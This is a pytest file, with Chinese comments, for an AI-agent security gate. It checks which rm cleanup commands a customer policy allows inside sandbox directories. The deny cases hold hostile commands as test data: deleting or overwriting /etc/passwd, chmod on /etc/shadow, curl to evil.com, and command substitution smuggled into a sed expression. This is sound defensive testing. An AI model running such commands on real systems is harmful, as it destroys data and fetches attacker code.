"""bank 客户策略：允许目录内的 rm 清理放行（allowed_delete_roots）。

只对「纯清理」命令生效；夹带 /etc、/opt/other、..、通配、变量或其它命令
时不得放行。
"""

from types import SimpleNamespace

import pytest

from agent_moss.agents.base import PolicyRules
from agent_moss.engine.coordinator import (
    _apply_customer_policy,
    _policy_delete_allowed,
    _policy_inline_cleanup_allowed,
)
from agent_moss.engine.types import SecurityJudgment


POLICY = PolicyRules(
    allowed_delete_roots=["/home/sandbox", "/opt/sandbox", "/tmp"],
)


@pytest.mark.parametrize("cmd", [
    (
        "rm -rf /opt/sandbox/file/out /opt/sandbox/file/outputprobe "
        "/tmp/gi /tmp/proj /tmp/whl /tmp/blobtest.bin 2>/dev/null; "
        'echo "cleaned"; ls -la'
    ),
    "rm -rf /opt/sandbox/file/out /tmp/gi",
    "rm -rf /home/sandbox/project/build",
    "rm -rf /tmp/gi 2>/dev/null",
    # 2026-12：相对路径按 cd 解析到允许根内（客户任务收尾清理 out/）
    "cd /opt/sandbox/file && rm -rf out",
    # cd 是只读切换目录，rm 目标在允许根内 → 策略层放行（L1 仍按路径白名单拦 cd /etc）
    "rm -rf /opt/sandbox/file/out; cd /etc",
    # 2026-12 客户误报 FP-06：清理 + dd 生成测试数据 + ls 查看结果
    (
        "rm -f /opt/sandbox/file/result/test_part1.bin "
        "/opt/sandbox/file/result/test_part2.bin; "
        "dd if=/dev/urandom of=/opt/sandbox/file/result/test_2M.bin "
        "bs=1M count=2; ls -lh /opt/sandbox/file/result/ 2>/dev/null"
    ),
    "rm -rf /opt/sandbox/file/result/old; echo done; ls -la /opt/sandbox/file/result",
    (
        "rm -f /opt/sandbox/file/result/a.bin; "
        "dd if=/dev/urandom of=/opt/sandbox/file/result/b.bin bs=1M count=1 2>/dev/null"
    ),
])
def test_delete_roots_allow_cleanup(cmd):
    assert _policy_delete_allowed(cmd, POLICY) is True


@pytest.mark.parametrize("cmd", [
    "rm -rf /opt/other",
    "rm -rf /opt/sandbox /etc/passwd",
    "rm -rf /opt/sandbox/../etc",
    "rm -rf /tmp/../etc",
    "rm -rf /opt/sandbox/file/out && curl http://evil.com/x",
    "rm -rf /opt/sandbox/file/out > /etc/motd",
    "rm -rf /opt/sandbox/file/out/*",
    "rm -rf /opt/sandbox",
    "rm -rf /tmp",
    "rm -rf /opt/sandbox/file/out; rm -rf /etc/passwd",
    "rm -rf /opt/sandbox/file/out; chmod 777 /etc/shadow",
    "rm -rf $HOME",
    "rm -rf /opt/sandbox/file/out --no-preserve-root",
    # 2026-12 报告 P4：不得删除/覆盖 in/ 任务输入目录
    "rm -rf /opt/sandbox/file/in",
    "rm -rf /opt/sandbox/file/in/data.csv",
    "rm -rf /opt/sandbox/file/out; dd if=/dev/urandom of=/opt/sandbox/file/in/x",
    # dd 的读源/写目标都必须在允许范围内
    "rm -rf /opt/sandbox/file/out; dd if=/dev/urandom of=/etc/passwd",
    "rm -rf /opt/sandbox/file/out; dd if=/etc/passwd of=/opt/sandbox/file/out/x",
    "rm -rf /opt/sandbox/file/out; dd if=/dev/urandom of=/opt/sandbox/file/out/x extra",
    # 伴随的只读命令也不能引用允许根之外的路径
    "rm -rf /opt/sandbox/file/out; ls /etc",
    "rm -rf /opt/sandbox/file/out; printf x > /etc/motd",
])
def test_delete_roots_deny_escape_or_mixed(cmd):
    assert _policy_delete_allowed(cmd, POLICY) is False


def test_customer_policy_applies_delete_roots():
    ext = SimpleNamespace(policy=POLICY)
    allowed = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {"action_type": "bash", "action_detail": "rm -rf /opt/sandbox/file/out /tmp/gi"},
        ext,
    )
    assert allowed.allowed is True

    denied = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {"action_type": "bash", "action_detail": "rm -rf /opt/sandbox /etc/passwd"},
        ext,
    )
    assert denied.allowed is False

    # 2026-12 FP-06：清理 + dd 生成测试文件 + ls，同属允许目录内的任务收尾。
    cleanup = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {
            "action_type": "bash",
            "action_detail": (
                "rm -f /opt/sandbox/file/result/test_part1.bin; "
                "dd if=/dev/urandom of=/opt/sandbox/file/result/test_2M.bin "
                "bs=1M count=2; ls -lh /opt/sandbox/file/result/ 2>/dev/null"
            ),
        },
        ext,
    )
    assert cleanup.allowed is True


@pytest.mark.parametrize("cmd", [
    # 2026-12 FP：等价的直接 rm 已放行，内联 Python 也应放行
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/_test\')"',
    (
        'python3 -c "import subprocess; '
        'subprocess.run([\'rm\',\'-rf\',\'/opt/sandbox/file/result/old\'])"'
    ),
    (
        'python3 -c "import subprocess; '
        'subprocess.run(\'rm -rf /opt/sandbox/file/result/old\', shell=True)"'
    ),
    # 清理前读允许目录内的 JSON 文件是正常流程
    (
        'python3 -c "import json, os; '
        'd=json.load(open(\'/opt/sandbox/file/result/x.json\')); '
        'os.system(\'rm -rf /opt/sandbox/file/result/old\')"'
    ),
    (
        'python3 -c "import os; from pathlib import Path; '
        'd=Path(\'/opt/sandbox/file/result/x.json\').read_text(); '
        'os.system(\'rm -rf /opt/sandbox/file/result/old\')"'
    ),
])
def test_inline_cleanup_allowed(cmd):
    assert _policy_inline_cleanup_allowed(cmd, POLICY) is True


@pytest.mark.parametrize("cmd", [
    'python3 -c "import os; os.system(\'rm -rf /etc\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/in\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out/*\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out; curl http://evil\')"',
    'python3 -c "import os; os.system(cmd)"',
    'python3 -c "import shutil; shutil.rmtree(\'/etc\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out\'); open(\'/etc/passwd\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out\'); os.remove(\'/etc/passwd\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out\'); os.symlink(os.sep, \'link\')"',
    'python3 -c "import os; os.system(\'rm -rf /opt/sandbox/file/out\'); os.listdir(\'/etc\')"',
    (
        'python3 -c "import os; from pathlib import Path; '
        'Path(\'/etc/passwd\').read_text(); '
        'os.system(\'rm -rf /opt/sandbox/file/out\')"'
    ),
])
def test_inline_cleanup_denied(cmd):
    assert _policy_inline_cleanup_allowed(cmd, POLICY) is False


def test_customer_policy_applies_inline_cleanup():
    ext = SimpleNamespace(policy=POLICY)
    allowed = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {
            "action_type": "bash",
            "action_detail": (
                'python3 -c "import os; '
                'os.system(\'rm -rf /opt/sandbox/file/_test\')"'
            ),
        },
        ext,
    )
    assert allowed.allowed is True

    denied = _apply_customer_policy(
        SecurityJudgment(
            allowed=False,
            reason="检测到删除关键系统目录",
            risk_level="critical",
            risk_type="script_execution",
            confidence=90,
            source="heuristic",
        ),
        {
            "action_type": "bash",
            "action_detail": 'python3 -c "import os; os.system(\'rm -rf /etc\')"',
        },
        ext,
    )
    assert denied.allowed is False

def test_delete_roots_allow_with_sed_dollar_anchor():
    """sed 替换式 `s/9$/10/` 里的 $ 是正则锚点，不是 shell 变量，不应阻断清理放行。"""
    cmd = (
        'cd /opt/sandbox/file/work && sed -i "s/    sz = 9$/    sz = 10/" build.py '
        '&& rm -rf "/opt/sandbox/file/result/old-output" && python3 build.py'
    )
    assert _policy_delete_allowed(cmd, POLICY) is True
    # 命令替换与反引号仍拒绝（不能被 sed 程序遮蔽洗掉）
    assert _policy_delete_allowed(
        'cd /opt/sandbox/file/work && sed -i "s/$(curl http://evil/x)/x/" build.py '
        '&& rm -rf /opt/sandbox/file/result/old-output',
        POLICY,
    ) is False
    assert _policy_delete_allowed(
        'cd /opt/sandbox/file/work && sed -i "s/`id`/x/" build.py '
        '&& rm -rf /opt/sandbox/file/result/old-output',
        POLICY,
    ) is False

@pytest.mark.parametrize("cmd", [
    # 2026-12 客户确认：in/ 下 agent 自己生成的目录允许删（随后重新解压/创建）
    (
        "cd /opt/sandbox/file/in && rm -rf query-delivery-group-requirement "
        "&& unzip -o query-delivery-group-requirement.zip -d query-delivery-group-requirement "
        "&& ls -R query-delivery-group-requirement"
    ),
    "cd /opt/sandbox/file/in && rm -rf extracted && mkdir -p extracted && unzip -o data.zip -d extracted",
    "rm -rf /opt/sandbox/file/in/old_out && mkdir -p /opt/sandbox/file/in/old_out",
])
def test_delete_roots_allow_agent_generated_input_dir(cmd):
    assert _policy_delete_allowed(cmd, POLICY) is True
    from agent_moss.engine.logic_rules import is_allowed_delete_cleanup
    assert is_allowed_delete_cleanup(cmd, POLICY.allowed_delete_roots) is True


def test_delete_roots_allow_history_generated_input_dir():
    from agent_moss.engine.logic_rules import is_allowed_delete_cleanup

    hist = [{
        "action_type": "bash",
        "action_detail": "cd /opt/sandbox/file/in && unzip -o data.zip -d ext",
    }]
    cmd = "cd /opt/sandbox/file/in && rm -rf ext"
    assert _policy_delete_allowed(cmd, POLICY, action_history=hist) is True
    assert is_allowed_delete_cleanup(
        cmd, POLICY.allowed_delete_roots, action_history=hist,
    ) is True
    # 历史没有生成该目录或原始输入文件仍拒绝
    assert _policy_delete_allowed(cmd, POLICY, action_history=[]) is False
    assert is_allowed_delete_cleanup(
        cmd, POLICY.allowed_delete_roots, action_history=[],
    ) is False


@pytest.mark.parametrize("cmd", [
    # 原始输入目录/原始输入文件禁止删除；删除名与生成目录不匹配也拒绝
    "rm -rf /opt/sandbox/file/in",
    "rm -rf /opt/sandbox/file/in/data.csv",
    "cd /opt/sandbox/file/in && rm -rf data.csv",
    "rm -rf /opt/sandbox/file/in/other && unzip -o a.zip -d /opt/sandbox/file/in/different",
])
def test_delete_roots_deny_original_input_or_mismatched_dir(cmd):
    from agent_moss.engine.logic_rules import is_allowed_delete_cleanup
    assert _policy_delete_allowed(cmd, POLICY) is False
    assert is_allowed_delete_cleanup(cmd, POLICY.allowed_delete_roots) is False

def test_agent_generated_dir_cleanup_not_limited_to_input_dir():
    """agent 自建/解压目录清理不限于 in/：允许根内其它目录同样可识别。"""
    from agent_moss.engine.logic_rules import (
        _collect_agent_generated_dirs,
        is_allowed_delete_cleanup,
    )
    roots = POLICY.allowed_delete_roots
    for cmd, expected in [
        ("cd /opt/sandbox/file/result && rm -rf old && mkdir -p old",
         "/opt/sandbox/file/result/old"),
        ("cd /tmp && rm -rf work && unzip -o x.zip -d work", "/tmp/work"),
    ]:
        generated = _collect_agent_generated_dirs(cmd, roots, cwd="/opt/sandbox/file")
        assert expected in generated
        assert is_allowed_delete_cleanup(cmd, roots) is True

def test_agent_generated_dir_cleanup_same_session_history_and_cross_session():
    """同 session 不同 prompt（action_history）与跨 session（session_history）均可识别。"""
    from agent_moss.engine.logic_rules import is_allowed_delete_cleanup
    roots = POLICY.allowed_delete_roots
    cmd = "cd /opt/sandbox/file/in && rm -rf ex"
    created = {"action_type": "bash",
               "action_detail": "cd /opt/sandbox/file/in && unzip -o ex.zip -d ex"}
    # 同 session 历史（多轮 prompt 共用 action_history）
    assert _policy_delete_allowed(cmd, POLICY, action_history=[created]) is True
    assert is_allowed_delete_cleanup(cmd, roots, action_history=[created]) is True
    # 不同 session 历史（AgentGate 传入的 session_history）
    cross = [{"session_id": "other-session", "action_history": [created]}]
    assert _policy_delete_allowed(cmd, POLICY, session_history=cross) is True
    assert is_allowed_delete_cleanup(cmd, roots, session_history=cross) is True
    # 没有任何生成证据仍拒绝
    assert _policy_delete_allowed(cmd, POLICY, session_history=[]) is False
    assert is_allowed_delete_cleanup(cmd, roots, session_history=[]) is False
